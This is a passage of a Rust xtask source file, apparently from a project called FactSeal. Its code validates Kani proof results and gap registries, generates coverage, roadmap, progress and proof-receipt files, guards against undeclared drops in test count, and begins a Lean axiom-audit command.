    let pass_set: HashSet<String> = fs::read_to_string(r.join("proofs/kani_results.tsv"))
        .map(|t| {
            t.lines()
                .skip(1)
                .filter_map(|l| {
                    let c: Vec<&str> = l.split('\t').collect();
                    if c.len() >= 2 && c[1] == "PASS" {
                        Some(c[0].to_string())
                    } else {
                        None
                    }
                })
                .collect()
        })
        .unwrap_or_default();
    let gap_ids: HashSet<String> = read_json("proofs/gaps.json")
        .get("gaps")
        .and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(|g| g.get("id").and_then(Value::as_str).map(String::from))
                .collect()
        })
        .unwrap_or_default();
    let mut err = false;
    let hset: HashSet<String> = harnesses.iter().cloned().collect();
    for h in &harnesses {
        if !exp.contains_key(h) {
            println!("[expected][FAIL] harness 未在 expected 声明：{h}");
            err = true;
        }
    }
    for h in exp.keys() {
        if !hset.contains(h) {
            println!("[expected][FAIL] expected 含未知 harness：{h}");
            err = true;
        }
    }
    for h in &harnesses {
        match exp.get(h).map(String::as_str) {
            Some("PASS") => {
                if !pass_set.contains(h) {
                    println!(
                        "[expected][FAIL] {h} 期望 PASS 但无 PASS 记录（UNVERIFIED 视为不通过）"
                    );
                    err = true;
                }
            }
            Some("INTRACTABLE") => {
                if !gap_ids.contains(h) {
                    println!("[expected][FAIL] {h} 标 INTRACTABLE 但未在 gaps 登记");
                    err = true;
                }
            }
            other => {
                println!("[expected][FAIL] {h} expected 非法/缺失：{other:?}");
                err = true;
            }
        }
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!(
            "[expected][ok] {} harness 期望与实际一致（PASS 有记录 / INTRACTABLE 已登记）",
            harnesses.len()
        );
        ExitCode::SUCCESS
    }
}

/// gaps 机读登记校验（Rust 实现替代 scripts/gaps_check.py）。
fn gaps_check() -> ExitCode {
    let r = root();
    let gaps_path = r.join("proofs/gaps.json");
    if !gaps_path.exists() {
        println!("[gaps][FAIL] 缺 proofs/gaps.json");
        return ExitCode::FAILURE;
    }
    let data: Value = fs::read_to_string(&gaps_path)
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or(Value::Null);
    let gaps = data
        .get("gaps")
        .and_then(Value::as_array)
        .cloned()
        .unwrap_or_default();
    let req = ["id", "area", "reason", "impact", "owner", "fallback"];
    let mut err = false;
    let mut ids: Vec<String> = Vec::new();
    for g in &gaps {
        let id = g
            .get("id")
            .and_then(Value::as_str)
            .unwrap_or("?")
            .to_string();
        for k in req {
            if g.get(k).map(nonempty_str).map(|b| !b).unwrap_or(true) {
                println!("[gaps][FAIL] 条目缺字段 {k}: {id}");
                err = true;
            }
        }
        ids.push(id);
    }
    if ids.iter().collect::<HashSet<_>>().len() != ids.len() {
        println!("[gaps][FAIL] 存在重复 id");
        err = true;
    }
    let intractable: HashSet<String> = {
        let exp = r.join("proofs/expected_kani.json");
        let v: Value = fs::read_to_string(&exp)
            .ok()
            .and_then(|t| serde_json::from_str(&t).ok())
            .unwrap_or(Value::Null);
        v.get("harnesses")
            .and_then(Value::as_array)
            .map(|arr| {
                arr.iter()
                    .filter(|h| h.get("expected").and_then(Value::as_str) == Some("INTRACTABLE"))
                    .filter_map(|h| h.get("name").and_then(Value::as_str).map(String::from))
                    .collect()
            })
            .unwrap_or_default()
    };
    let idset: HashSet<String> = ids.iter().cloned().collect();
    let mut missing: Vec<&String> = intractable.iter().filter(|n| !idset.contains(*n)).collect();
    missing.sort();
    if !missing.is_empty() {
        println!("[gaps][FAIL] INTRACTABLE 未在 gaps 登记：{missing:?}");
        err = true;
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!(
            "[gaps][ok] {} 条 gap 登记合法（字段齐全、id 唯一）",
            gaps.len()
        );
        ExitCode::SUCCESS
    }
}

fn read_json_rel(r: &Path, rel: &str) -> Value {
    fs::read_to_string(r.join(rel))
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or(Value::Null)
}

fn walk_rs(dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(dir) else {
        return out;
    };
    for e in rd.flatten() {
        let p = e.path();
        if p.is_dir() {
            out.extend(walk_rs(&p));
        } else if p.extension().and_then(|s| s.to_str()) == Some("rs") {
            out.push(p);
        }
    }
    out
}

/// 提取 docs/PROOF_CHAIN.md 的 proof-chain fenced JSON 的 chain 数组。
fn extract_proof_chain(r: &Path) -> Vec<Value> {
    let Ok(t) = fs::read_to_string(r.join("docs/PROOF_CHAIN.md")) else {
        return vec![];
    };
    let Some(b) = t.find("<!-- proof-chain:begin -->") else {
        return vec![];
    };
    let rest = &t[b..];
    let Some(e) = rest.find("<!-- proof-chain:end -->") else {
        return vec![];
    };
    let block = &rest[..e];
    let Some(jb) = block.find("```json") else {
        return vec![];
    };
    let after = &block[jb + 7..];
    let Some(je) = after.find("```") else {
        return vec![];
    };
    serde_json::from_str::<Value>(after[..je].trim())
        .ok()
        .and_then(|v| v.get("chain").and_then(Value::as_array).cloned())
        .unwrap_or_default()
}

fn scan_pub_fn(t: &str) -> Vec<String> {
    let mut out = Vec::new();
    let b = t.as_bytes();
    let mut i = 0;
    while let Some(pos) = t[i..].find("pub fn ") {
        let start = i + pos + 7;
        let mut j = start;
        while j < b.len() && (b[j].is_ascii_alphanumeric() || b[j] == b'_') {
            j += 1;
        }
        if j > start {
            if let Ok(s) = std::str::from_utf8(&b[start..j]) {
                out.push(s.to_string());
            }
        }
        i = if j > start { j } else { start };
    }
    out
}

fn kani_reach_build(r: &Path) -> Value {
    let mut hs: Vec<String> = Vec::new();
    if let Some(o) = read_json_rel(r, "crates/core/kani-list.json")
        .get("harnesses")
        .and_then(Value::as_object)
    {
        for arr in o.values() {
            for h in arr.as_array().into_iter().flatten() {
                if let Some(s) = h.as_str() {
                    hs.push(s.to_string());
                }
            }
        }
    }
    let mut fns: Vec<(String, String)> = Vec::new();
    for p in walk_rs(&r.join("crates/core/src")) {
        let text = fs::read_to_string(&p).unwrap_or_default();
        let rel = p
            .strip_prefix(r)
            .map(|x| x.to_string_lossy().to_string())
            .unwrap_or_default();
        for name in scan_pub_fn(&text) {
            if !fns.iter().any(|(n, _)| n == &name) {
                fns.push((name, rel.clone()));
            }
        }
    }
    let ledger = fs::read_to_string(r.join("proofs/ledger.tsv")).unwrap_or_default();
    let blob = format!("{}\n{}", hs.join(" "), ledger);
    let mut referenced: Vec<String> = fns
        .iter()
        .filter(|(n, _)| blob.contains(n.as_str()))
        .map(|(n, _)| n.clone())
        .collect();
    referenced.sort();
    let mut unreferenced: Vec<String> = fns
        .iter()
        .filter(|(n, _)| !blob.contains(n.as_str()))
        .map(|(n, _)| n.clone())
        .collect();
    unreferenced.sort();
    json!({
        "public_fns": fns.len(),
        "referenced": referenced.len(),
        "unreferenced_count": unreferenced.len(),
        "unreferenced": unreferenced,
        "note": "启发式：源码 pub fn 名是否出现在 harness 名或 ledger 文本中；仅作可达性线索，非精确调用图",
    })
}

fn render_reach_md(d: &Value) -> String {
    let mut s = String::new();
    s.push_str("# Kani 覆盖 / 可达性 gap map\n\n| 指标 | 值 |\n|---|---|\n");
    s.push_str(&format!("| 源码 pub fn 总数 | {} |\n", d["public_fns"]));
    s.push_str(&format!("| 在证据中出现的 | {} |\n", d["referenced"]));
    s.push_str(&format!(
        "| 未出现的（可达性待审候选） | {} |\n\n",
        d["unreferenced_count"]
    ));
    s.push_str("> 启发式线索，非精确调用图。未出现者需人工判断是否有 harness/测试覆盖。\n\n");
    let unref = d["unreferenced"].as_array().cloned().unwrap_or_default();
    if !unref.is_empty() {
        s.push_str("待审候选（前 30）：\n\n");
        for f in unref.iter().take(30) {
            if let Some(x) = f.as_str() {
                s.push_str(&format!("- `{x}`\n"));
            }
        }
        s.push('\n');
    }
    s.push_str("<!-- reachability:begin -->\n```json\n");
    s.push_str(&serde_json::to_string_pretty(d).unwrap_or_default());
    s.push_str("\n```\n<!-- reachability:end -->\n");
    s
}

fn kani_reach_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let d = kani_reach_build(&r);
    if sub.first().map(String::as_str) == Some("--write") {
        let _ = fs::write(
            r.join("proofs/reachability.json"),
            format!("{}\n", serde_json::to_string_pretty(&d).unwrap_or_default()),
        );
        let _ = fs::write(r.join("proofs/KANI_COVERAGE.md"), render_reach_md(&d));
        println!("[reach] wrote proofs/KANI_COVERAGE.md + reachability.json");
        return ExitCode::SUCCESS;
    }
    if !r.join("proofs/reachability.json").exists() {
        println!("[reach][FAIL] 缺 proofs/reachability.json（先 --write）");
        return ExitCode::FAILURE;
    }
    let old = read_json_rel(&r, "proofs/reachability.json");
    let keys = [
        "public_fns",
        "referenced",
        "unreferenced_count",
        "unreferenced",
    ];
    let stale: Vec<&str> = keys
        .iter()
        .copied()
        .filter(|k| old.get(*k) != d.get(*k))
        .collect();
    if !stale.is_empty() {
        println!("[reach][FAIL] 陈旧（需重生成）：{stale:?}");
        return ExitCode::FAILURE;
    }
    println!(
        "[reach][ok] 可达性报告最新（pub_fns={}, 待审={}）",
        d["public_fns"], d["unreferenced_count"]
    );
    ExitCode::SUCCESS
}

fn proof_roadmap_build(r: &Path) -> Value {
    let mut counts: serde_json::Map<String, Value> = serde_json::Map::new();
    let ledger = fs::read_to_string(r.join("proofs/ledger.tsv")).unwrap_or_default();
    let mut lines = ledger.lines();
    let hdr = lines.next().unwrap_or("").trim_start_matches('\u{feff}');
    let hdrc: Vec<&str> = hdr.split('\t').collect();
    if let Some(ki) = hdrc.iter().position(|c| *c == "kind") {
        for line in lines {
            let c: Vec<&str> = line.split('\t').collect();
            if c.len() > ki {
                let k = c[ki].trim();
                if !k.is_empty() {
                    let e = counts.get(k).and_then(Value::as_u64).unwrap_or(0);
                    counts.insert(k.to_string(), Value::from(e + 1));
                }
            }
        }
    }
    let total: u64 = counts.values().filter_map(Value::as_u64).sum();
    let kp = fs::read_to_string(r.join("proofs/kani_results.tsv"))
        .map(|t| {
            t.lines()
                .skip(1)
                .filter(|l| {
                    let c: Vec<&str> = l.split('\t').collect();
                    c.len() >= 2 && c[1] == "PASS"
                })
                .count()
        })
        .unwrap_or(0);
    let gaps = read_json_rel(r, "proofs/gaps.json")
        .get("gaps")
        .and_then(Value::as_array)
        .map(|a| a.len())
        .unwrap_or(0);
    let layers: Vec<Value> = extract_proof_chain(r)
        .iter()
        .map(|l| {
            json!({
                "layer": l.get("layer").cloned().unwrap_or(Value::Null),
                "name": l.get("name").cloned().unwrap_or(Value::Null),
                "quantification": l.get("quantification").and_then(|q| q.get("scope")).cloned().unwrap_or(Value::Null),
                "per": l.get("per").cloned().unwrap_or(Value::String(String::new())),
            })
        })
        .collect();
    json!({
        "evidence_counts": Value::Object(counts),
        "total_evidence": total,
        "kani_pass": kp,
        "gaps": gaps,
        "layers": layers,
    })
}

fn render_roadmap_md(d: &Value) -> String {
    let mut s = String::new();
    s.push_str("# 证明进度路线图（ROADMAP）\n\n证据类型计数（来自 `proofs/ledger.tsv`）：\n\n| kind | 数量 |\n|---|---|\n");
    if let Some(o) = d["evidence_counts"].as_object() {
        let mut keys: Vec<&String> = o.keys().collect();
        keys.sort();
        for k in keys {
            s.push_str(&format!("| {} | {} |\n", k, o[k]));
        }
    }
    s.push_str(&format!("| **合计** | **{}** |\n\n", d["total_evidence"]));
    s.push_str(&format!(
        "Kani PASS 记录：**{}** 条；gap 登记：**{}** 条。\n\n",
        d["kani_pass"], d["gaps"]
    ));
    s.push_str("证明链分层（量化范围如实标注，见 `docs/PROOF_CHAIN.md`）：\n\n| 层 | 名称 | 量化范围 | per |\n|---|---|---|---|\n");
    for l in d["layers"].as_array().into_iter().flatten() {
        let g = |k: &str| l.get(k).and_then(Value::as_str).unwrap_or("").to_string();
        s.push_str(&format!(
            "| {} | {} | {} | {} |\n",
            g("layer"),
            g("name"),
            g("quantification"),
            g("per")
        ));
    }
    s.push_str("\n<!-- roadmap:begin -->\n```json\n");
    s.push_str(&serde_json::to_string_pretty(d).unwrap_or_default());
    s.push_str("\n```\n<!-- roadmap:end -->\n");
    s
}

fn proof_roadmap_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let d = proof_roadmap_build(&r);
    if sub.first().map(String::as_str) == Some("--write") {
        let _ = fs::write(
            r.join("proofs/roadmap.json"),
            format!("{}\n", serde_json::to_string_pretty(&d).unwrap_or_default()),
        );
        let _ = fs::write(r.join("proofs/ROADMAP.md"), render_roadmap_md(&d));
        println!("[roadmap] wrote proofs/ROADMAP.md + roadmap.json");
        return ExitCode::SUCCESS;
    }
    if !r.join("proofs/roadmap.json").exists() {
        println!("[roadmap][FAIL] 缺 proofs/roadmap.json（先 --write）");
        return ExitCode::FAILURE;
    }
    let old = read_json_rel(&r, "proofs/roadmap.json");
    let keys = [
        "evidence_counts",
        "total_evidence",
        "kani_pass",
        "gaps",
        "layers",
    ];
    let stale: Vec<&str> = keys
        .iter()
        .copied()
        .filter(|k| old.get(*k) != d.get(*k))
        .collect();
    if !stale.is_empty() {
        println!("[roadmap][FAIL] 陈旧（需重生成）：{stale:?}");
        return ExitCode::FAILURE;
    }
    println!("[roadmap][ok] 路线图与台账/证明链一致");
    ExitCode::SUCCESS
}

const SIMPLIFICATIONS: &[&str] = &[
    "单指令事务模型（one instruction per transaction）",
    "PDA 派生(SHA-256) 未建模（PDA 以 CPI 签名列表代替）",
    "runtime 事后 rent/lamport-sum/compute-budget/executable 检查未建模",
    "SPL delegates 未建模",
    "Kani 为有界模型检查（bounded），非全称",
    "L4/L5 为 golden/样例级验证，非穷举全称",
    "SHA-256 实现与 DB 引擎语义作为 trusted base",
];

fn sha_files_paths(r: &Path, paths: &[PathBuf]) -> String {
    let mut pairs: Vec<(String, PathBuf)> = paths
        .iter()
        .map(|p| {
            (
                p.strip_prefix(r)
                    .map(|x| x.to_string_lossy().to_string())
                    .unwrap_or_default(),
                p.clone(),
            )
        })
        .collect();
    pairs.sort_by(|a, b| a.0.cmp(&b.0));
    let mut h = Sha256::new();
    for (rel, p) in pairs {
        h.update(rel.as_bytes());
        h.update([0u8]);
        h.update(fs::read(&p).unwrap_or_default());
        h.update([0u8]);
    }
    h.finalize().iter().map(|x| format!("{x:02x}")).collect()
}

fn rust_sources(r: &Path) -> Vec<PathBuf> {
    let mut v = walk_rs(&r.join("crates/core/src"));
    v.extend(walk_rs(&r.join("crates/evidence/src")));
    v
}

fn rule_sources(r: &Path) -> Vec<PathBuf> {
    [
        "crates/core/src/cmdguard.rs",
        "crates/core/src/gate.rs",
        "crates/core/src/flowguard.rs",
    ]
    .iter()
    .map(|x| r.join(x))
    .filter(|p| p.exists())
    .collect()
}

fn proof_tool_version(r: &Path) -> Value {
    let lean = fs::read_to_string(r.join("lean/lean-toolchain"))
        .map(|s| s.trim().to_string())
        .unwrap_or_else(|_| "unknown".into());
    let kani = read_json_rel(r, "crates/core/kani-list.json")
        .get("kani-version")
        .and_then(Value::as_str)
        .map(String::from)
        .unwrap_or_else(|| "unknown".into());
    json!({ "lean": lean, "kani": kani })
}

fn promise_strength_list(r: &Path) -> Vec<Value> {
    let p = r.join("proofs/promise_strength.tsv");
    if !p.exists() {
        return vec![];
    }
    fs::read_to_string(&p)
        .unwrap_or_default()
        .lines()
        .skip(1)
        .filter_map(|line| {
            let c: Vec<&str> = line.split('\t').collect();
            if c.len() >= 3 && !c[0].trim().is_empty() {
                Some(
                    json!({ "id": c[0].trim(), "strength": c[1].trim(), "direction": c[2].trim() }),
                )
            } else {
                None
            }
        })
        .collect()
}

fn proof_receipt_build(r: &Path) -> Value {
    json!({
        "policy_version": "1",
        "source_hash": sha_files_paths(r, &rust_sources(r)),
        "rule_set_hash": sha_files_paths(r, &rule_sources(r)),
        "manifest_hash": sha_file(&r.join("proof-manifest.json")),
        "proof_tool_version": proof_tool_version(r),
        "proof_chain": extract_proof_chain(r),
        "simplifications": SIMPLIFICATIONS,
        "promise_strength": promise_strength_list(r),
        "generated_note": "由 factseal-xtask proof-receipt 生成；改动 core/evidence/规则/工具/manifest 后需重生成，否则 verify 判 stale",
    })
}

fn proof_receipt_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let receipt = r.join("proofs/proof-receipt.json");
    match sub.first().map(String::as_str).unwrap_or("verify") {
        "write" => {
            let d = proof_receipt_build(&r);
            let _ = fs::create_dir_all(r.join("proofs"));
            let _ = fs::write(
                &receipt,
                format!("{}\n", serde_json::to_string_pretty(&d).unwrap_or_default()),
            );
            println!("[receipt] wrote proofs/proof-receipt.json");
            ExitCode::SUCCESS
        }
        "--json" => {
            println!(
                "{}",
                serde_json::to_string_pretty(&proof_receipt_build(&r)).unwrap_or_default()
            );
            ExitCode::SUCCESS
        }
        _ => {
            if !receipt.exists() {
                println!("[receipt][FAIL] 缺 proofs/proof-receipt.json");
                return ExitCode::FAILURE;
            }
            let old = read_json_rel(&r, "proofs/proof-receipt.json");
            let new = proof_receipt_build(&r);
            let keys = [
                "policy_version",
                "source_hash",
                "rule_set_hash",
                "manifest_hash",
                "proof_tool_version",
            ];
            let stale: Vec<&str> = keys
                .iter()
                .copied()
                .filter(|k| old.get(*k) != new.get(*k))
                .collect();
            if !stale.is_empty() {
                println!("[receipt][FAIL] stale（绑定已变化，需重生成）：{stale:?}");
                return ExitCode::FAILURE;
            }
            println!("[receipt][ok] 证明↔版本绑定一致（source/rule/manifest/tool）");
            ExitCode::SUCCESS
        }
    }
}

fn pct(d: usize, t: usize) -> f64 {
    if t == 0 {
        0.0
    } else {
        ((d as f64 * 100.0 / t as f64) * 10.0).round() / 10.0
    }
}

/// 进度看板计算（Rust 实现替代 scripts/progress.py）：tasks 与 release 双口径 -> web/progress.json。
fn progress_cmd(_sub: &[String]) -> ExitCode {
    let r = root();
    let read_tasks = |relative: &str| -> Value {
        let text = fs::read_to_string(r.join(relative));
        let Ok(text) = text else {
            return json!({"source": relative, "done": 0, "total": 0, "pct": 0.0, "groups": [], "state": "unknown", "reason": "清单读取失败"});
        };
        let mut groups = Vec::new();
        let mut current: Option<(String, usize, usize)> = None;
        let mut done = 0usize;
        let mut total = 0usize;
        for line in text.lines() {
            if let Some(name) = line.strip_prefix("## ") {
                if let Some((name, group_done, group_total)) = current.take() {
                    if group_total > 0 {
                        groups.push(json!({"name": name, "done": group_done, "total": group_total, "pct": pct(group_done, group_total)}));
                    }
                }
                current = Some((name.trim().to_string(), 0, 0));
                continue;
            }
            let line = line.trim_start();
            let Some(rest) = line.strip_prefix("- [") else {
                continue;
            };
            let bytes = rest.as_bytes();
            if bytes.len() < 2 || bytes[1] != b']' {
                continue;
            }
            if !matches!(bytes[0], b'x' | b'X' | b' ') {
                continue;
            }
            total += 1;
            let Some(group) = current.as_mut() else {
                continue;
            };
            group.2 += 1;
            if bytes[0] != b' ' {
                done += 1;
                group.1 += 1;
            }
        }
        if let Some((name, group_done, group_total)) = current {
            if group_total > 0 {
                groups.push(json!({"name": name, "done": group_done, "total": group_total, "pct": pct(group_done, group_total)}));
            }
        }
        let state = if total == 0 { "unknown" } else { "pass" };
        json!({"source": relative, "done": done, "total": total, "pct": pct(done, total), "groups": groups, "state": state})
    };
    let compliance = read_tasks(".codeartsdoer/specs/compliance_gate/tasks.md");
    let experience = read_tasks(".codeartsdoer/specs/product_experience/tasks.md");
    let done = compliance["done"].as_u64().unwrap_or(0) as usize;
    let total = compliance["total"].as_u64().unwrap_or(0) as usize;
    let groups = compliance["groups"].clone();
    let mut rd = 0usize;
    let mut rt = 0usize;
    let mut ritems: Vec<Value> = Vec::new();
    for line in fs::read_to_string(r.join("docs/RELEASE_READINESS.md"))
        .unwrap_or_default()
        .lines()
    {
        let l = line.trim_start();
        if let Some(rest) = l.strip_prefix("- [") {
            let b = rest.as_bytes();
            if b.len() >= 2 && b[1] == b']' && (b[0] == b'x' || b[0] == b'X' || b[0] == b' ') {
                rt += 1;
                let d = b[0] != b' ';
                if d {
                    rd += 1;
                }
                let name = if rest.len() > 3 {
                    rest[3..].trim().replace("**", "")
                } else {
                    String::new()
                };
                let name: String = name.chars().take(90).collect();
                ritems.push(json!({"name":name,"done":d}));
            }
        }
    }
    let git_out = |args: &[&str]| -> String {
        Command::new("git")
            .args(args)
            .output()
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
            .unwrap_or_default()
    };
    let branch = {
        let x = git_out(&["rev-parse", "--abbrev-ref", "HEAD"]);
        if x.is_empty() {
            "?".to_string()
        } else {
            x
        }
    };
    let commit = {
        let x = git_out(&["rev-parse", "--short", "origin/main"]);
        if x.is_empty() {
            let y = git_out(&["rev-parse", "--short", "HEAD"]);
            if y.is_empty() {
                "?".to_string()
            } else {
                y
            }
        } else {
            x
        }
    };
    let assessment = fs::read_to_string(r.join("web/release-assessment.json"))
        .ok()
        .and_then(|text| serde_json::from_str::<Value>(&text).ok());
    let released = assessment
        .as_ref()
        .and_then(|value| value.get("status"))
        .and_then(Value::as_str)
        .map(|status| status == "released")
        .unwrap_or(false);
    let assessment_status = assessment
        .as_ref()
        .and_then(|value| value.get("status"))
        .cloned()
        .unwrap_or_else(|| json!("未核实"));
    let assessment_schema = assessment
        .as_ref()
        .and_then(|value| value.get("schema_version"))
        .cloned()
        .unwrap_or_else(|| json!(""));
    let assessment_generated_at = assessment
        .as_ref()
        .and_then(|value| value.get("generated_at"))
        .cloned()
        .unwrap_or_else(|| json!(""));
    let updated = Command::new("date")
        .arg("+%Y-%m-%d %H:%M")
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_default();
    let data = json!({
        "tasks": {"done": done, "total": total, "pct": pct(done, total)},
        "task_lists": {"compliance_gate": compliance, "product_experience": experience},
        "release": {"done": rd, "total": rt, "pct": pct(rd, rt), "items": ritems},
        "branch": branch, "commit": commit, "released": released,
        "readiness": {"status": assessment_status, "schema_version": assessment_schema, "generated_at": assessment_generated_at, "source": "web/release-assessment.json"},
        "updated_at": updated,
        "groups": groups,
    });
    let _ = fs::create_dir_all(r.join("web"));
    let _ = fs::write(
        r.join("web/progress.json"),
        format!(
            "{}\n",
            serde_json::to_string_pretty(&data).unwrap_or_default()
        ),
    );
    println!(
        "tasks {}/{}={:.1}% | release {}/{}={:.1}% released={} commit={}({}) -> web/progress.json",
        done,
        total,
        pct(done, total),
        rd,
        rt,
        pct(rd, rt),
        if released { "True" } else { "False" },
        commit,
        branch
    );
    ExitCode::SUCCESS
}

fn walk_exts(dir: &Path, exts: &[&str]) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(dir) else {
        return out;
    };
    for e in rd.flatten() {
        let p = e.path();
        let name = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
        if p.is_dir() {
            if name == "target" || name == ".lake" {
                continue;
            }
            out.extend(walk_exts(&p, exts));
        } else if p
            .extension()
            .and_then(|s| s.to_str())
            .map(|x| exts.contains(&x))
            .unwrap_or(false)
        {
            out.push(p);
        }
    }
    out
}

fn evidence_source_hash(r: &Path) -> String {
    sha_files_paths(r, &walk_exts(r, &["rs", "lean", "toml"]))
}

fn test_count_scan(r: &Path) -> u64 {
    let mut n = 0u64;
    for p in walk_exts(r, &["rs"]) {
        if p.to_string_lossy().contains("/xtask/") {
            continue;
        }
        let t = fs::read_to_string(&p).unwrap_or_default();
        n += t.matches("#[test]").count() as u64;
        n += t.matches("#[tokio::test]").count() as u64;
        n += t.matches("#[kani::proof").count() as u64;
    }
    n
}

/// 证据收据（Rust 实现替代 scripts/evidence_receipt.py）：source_hash + test_count + 单调性(+base 理由)。
fn evidence_receipt_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let ev_path = r.join("web/evidence.json");
    let base_path = r.join("proofs/evidence_baseline.json");
    let env_reason = std::env::var("FACTSEAL_TEST_DECREASE_REASON")
        .unwrap_or_default()
        .trim()
        .to_string();
    let coverage_floor: f64 = std::env::var("FACTSEAL_COVERAGE_FLOOR")
        .ok()
        .and_then(|s| s.trim().parse().ok())
        .unwrap_or(0.0);
    let write = sub.first().map(|s| s == "--write").unwrap_or(false);
    let sh = evidence_source_hash(&r);
    let tc = test_count_scan(&r);
    let base = read_json_rel(&r, "proofs/evidence_baseline.json");
    let peak = base
        .get("peak_test_count")
        .and_then(Value::as_u64)
        .unwrap_or(0);
    if write {
        let mut ev = read_json_rel(&r, "web/evidence.json");
        if !ev.is_object() {
            ev = json!({});
        }
        let ev_reason = ev
            .get("test_decrease_reason")
            .and_then(Value::as_str)
            .unwrap_or("")
            .trim()
            .to_string();
        let base_reason = base
            .get("test_decrease_reason")
            .and_then(Value::as_str)
            .unwrap_or("")
            .trim()
            .to_string();
        let reason = if !env_reason.is_empty() {
            env_reason.clone()
        } else if !ev_reason.is_empty() {
            ev_reason
        } else {
            base_reason
        };
        if tc < peak && reason.is_empty() {
            println!("[evidence][FAIL] 测试数下降 {peak}->{tc} 且未声明理由(FACTSEAL_TEST_DECREASE_REASON)，拒绝签发");
            return ExitCode::FAILURE;
        }
        let new_peak = peak.max(tc);
        let prev_sh = ev
            .get("source_hash")
            .and_then(Value::as_str)
            .map(String::from);
        let stale = prev_sh.as_deref().map(|p| p != sh).unwrap_or(false);
        if let Value::Object(o) = &mut ev {
            o.insert("source_hash".into(), Value::String(sh.clone()));
            o.insert("test_count".into(), Value::from(tc));
            o.insert("coverage_floor".into(), json!(coverage_floor));
            o.insert("stale".into(), Value::Bool(stale));
            o.insert("test_decrease_reason".into(), Value::String(reason.clone()));
        }
        let _ = fs::write(
            &ev_path,
            format!(
                "{}\n",
                serde_json::to_string_pretty(&ev).unwrap_or_default()
            ),
        );
        let base_new = json!({"peak_test_count": new_peak, "test_decrease_reason": reason});
        let _ = fs::write(
            &base_path,
            format!(
                "{}\n",
                serde_json::to_string_pretty(&base_new).unwrap_or_default()
            ),
        );
        println!("[evidence] 写入 source_hash / test_count={tc} / coverage_floor / stale；峰值={new_peak}");
        return ExitCode::SUCCESS;
    }
    let ev = read_json_rel(&r, "web/evidence.json");
    if ev.get("source_hash").is_none() {
        println!("[evidence][FAIL] 证据收据缺 source_hash（先 --write）");
        return ExitCode::FAILURE;
    }
    let mut err = false;
    if ev.get("source_hash").and_then(Value::as_str) != Some(sh.as_str()) {
        println!("[evidence][FAIL] source_hash 陈旧（源码已变更，需重签）");
        err = true;
    }
    let ev_reason = ev
        .get("test_decrease_reason")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_string();
    let base_reason = base
        .get("test_decrease_reason")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_string();
    let stored = if !ev_reason.is_empty() {
        ev_reason
    } else {
        base_reason
    };
    if tc < peak && env_reason.is_empty() && stored.is_empty() {
        println!("[evidence][FAIL] 测试数 {tc} 低于峰值 {peak}（删测未声明理由）");
        err = true;
    }
    if err {
        return ExitCode::FAILURE;
    }
    println!("[evidence][ok] source_hash 最新、测试数不低于峰值");
    ExitCode::SUCCESS
}

const ALLOWED_CORE: &[&str] = &["propext", "Classical.choice", "Quot.sound"];

fn py_set(items: &[String]) -> String {
    items
        .iter()
        .map(|s| format!("'{s}'"))
        .collect::<Vec<_>>()
        .join(", ")
}

/// 定理级公理依赖审计（Rust 实现替代 scripts/axiom_audit.py）：lake env lean 跑 #print axioms，依赖 ⊆ 白名单。
fn axiom_audit_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let lean = r.join("lean");
    let gs = lean.join("GateSpec.lean");
    let text = fs::read_to_string(&gs).unwrap_or_default();
    let mut names: Vec<String> = Vec::new();
    for line in text.lines() {
        let l = line.trim_start();
        if let Some(rest) = l.strip_prefix("theorem ") {
            let name: String = rest
                .chars()
                .take_while(|c| c.is_alphanumeric() || *c == '_')
                .collect();
            if !name.is_empty() {
                names.push(name);
            }
        }
    }
    let mut allowed: std::collections::BTreeSet<String> =
        ALLOWED_CORE.iter().map(|s| s.to_string()).collect();
    let man = read_json_rel(&r, "proof-manifest.json");
    for k in ["allowed_core_axioms", "allowed_axioms"] {
        if let Some(a) = man.get(k).and_then(Value::as_array) {
            for x in a.iter().filter_map(Value::as_str) {
                allowed.insert(x.to_string());
            }
        }
    }
    if sub.iter().any(|s| s == "--selftest") {
        let bad: Vec<String> = ["propext", "sorryAx"]
            .iter()
            .filter(|x| !allowed.contains(**x))
            .map(|x| x.to_string())
            .collect();
        if !bad.is_empty() {
            println!(
                "[selftest][ok] 检出白名单外公理 [{}] → 门禁会红",
                py_set(&bad)
            );
            return ExitCode::SUCCESS;
        }
        println!("[selftest][FAIL] 白名单异常，无法演示");
        return ExitCode::FAILURE;
    }
    let has_lake = Command::new("sh")
        .args(["-c", "command -v lake"])
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false);
    if !has_lake {
        println!("[axiom][skip] lake 未安装，跳过 #print axioms 审计（与 lean-build 门禁一致）");
        return ExitCode::SUCCESS;
    }
    if names.is_empty() {
        println!("[axiom][FAIL] GateSpec.lean 未发现 theorem");
        return ExitCode::FAILURE;
    }
    let mut body = String::from("import GateSpec\n");
    for n in &names {
        body.push_str(&format!("#print axioms FactSeal.Gate.{n}\n"));
    }
    let tmp = lean.join("__AxiomAudit.lean");
    if fs::write(&tmp, &body).is_err() {
        println!("[axiom][FAIL] 写临时文件失败");
        return ExitCode::FAILURE;
    }
    let out = Command::new("lake")
        .args(["env", "lean", tmp.to_string_lossy().as_ref()])
        .current_dir(&lean)
        .output();
    let _ = fs::remove_file(&tmp);
    let stdout = match out {
        Ok(o) if o.status.success() => String::from_utf8_lossy(&o.stdout).to_string(),
        Ok(_) => {
            println!("[axiom][FAIL] lake env lean 运行失败");
            return ExitCode::FAILURE;
        }
        Err(e) => {
            println!("[axiom][FAIL] 运行 lake 失败: {e}");
            return ExitCode::FAILURE;
        }
    };
